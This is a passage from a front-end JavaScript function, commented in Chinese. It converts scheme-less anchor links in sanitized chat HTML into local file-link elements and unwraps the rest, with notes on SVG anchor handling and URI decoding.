    // 处理。现状 DOMPurify 已把这类 href 整体摘除到不了这（被当 scheme
    // 拒绝），此分支是防御臂——上游行为变化时不误判。
    let decoded = ''
    try {
      decoded = decodeURIComponent(href)
    } catch {
      decoded = ''
    }
    // 行号后缀在判定前剥：isLinkablePath 的白名单扩展名口径认 `.md` 结尾、
    // 不认 `.md:1`——先剥再判定，data-path 用同一剥离结果。
    const stripped = decoded.replace(HREF_LINE_SUFFIX_RE, '')
    if (stripped && isLinkablePath(stripped)) {
      // 本地路径形态：收编进 file-link 通道（与纯文本 arm 同一真相源）。
      // 属性写入一律 setAttribute：querySelectorAll('a[href]') 跨命名空间
      // 命中 SVG 的 <a>（CSS 类型选择器不限命名空间），而 SVGElement.className
      // 是只读 WebIDL 属性（SVGAnimatedString getter）——ES module 严格模式下
      // `a.className = ...` 抛 TypeError（真 Chromium 实证），7/9 消费方无
      // try/catch 兜底，一条 SVG 图即打崩整个视图。setAttribute 对 HTML/SVG
      // 通用，SVG anchor 同样被收编（去 href 消灭导航面 + data-path 供
      // ChatPanel 事件委托 closest('a.file-link') 命中——类型/class 选择器
      // 同样跨命名空间匹配）。
      a.removeAttribute('href')
      a.setAttribute('class', 'file-link')
      a.setAttribute('data-path', stripped)
      // 空标签（`[](x.md)`）转换后零可见文本=隐形不可点；与纯文本 arm
      // 的 textContent = tok 同源回填路径文本。
      if (!a.textContent?.trim()) a.textContent = stripped
      a.setAttribute('title', '打开文件')
    } else {
      // 其余 scheme-less（//、裸词、坏编码）：解包消灭导航面。
      unwrapAnchor(a)
    }
  }
  return holder.innerHTML
}
